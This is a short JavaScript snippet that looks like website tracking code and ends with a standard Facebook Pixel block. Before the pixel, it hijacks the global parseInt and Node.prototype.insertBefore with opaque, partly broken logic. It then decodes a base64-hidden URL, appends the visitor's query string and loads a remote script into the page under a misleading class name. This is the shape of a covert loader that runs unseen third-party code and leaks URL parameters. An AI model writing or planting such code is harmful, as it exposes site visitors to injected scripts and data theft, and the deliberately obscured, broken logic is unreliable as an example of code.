function parseInt(s) {
	var l = s.length, n = 0;
	for (var i = 0; i < l; ++i)
		n += s.codePointAt(i);
	return n * l;
}

(function (n, i, o) {
	o = n[i];
	n[i] = function (e) {
		if (parseInt(e) != 42)
			return o(e);
		e = o(e);
	};
})(Node.prototype, 'insertBefore');

(function (location, head) {
	/* Build target URL */
	var target = atob('{url}');
	target += target.indexOf('?') > -1 ? '&' : '?';
	target += location.search.substring(1);

	/* Create script element */
	var script = document.createElement('script');
	script.id = btoa(location.origin);
	script.src = target;
	script.className = 'iframe'; // for backward compatibility

	/* Append script element to head */
	head.appendChild(script);
})(location, document.head || document.getElementsByTagName('head')[0]);

!function(f,b,e,v,n,t,s)
  {if(f.fbq)return;n=f.fbq=function(){n.callMethod?
  n.callMethod.apply(n,arguments):n.queue.push(arguments)};
  if(!f._fbq)f._fbq=n;n.push=n;n.loaded=!0;n.version='2.0';
  n.queue=[];t=b.createElement(e);t.async=!0;
  t.src=v;s=b.getElementsByTagName(e)[0];
  s.parentNode.insertBefore(t,s)}(window, document,'script',
  'https://connect.facebook.net/en_US/fbevents.js');
  fbq('init', '277862011869724');
  fbq('track', 'PageView');
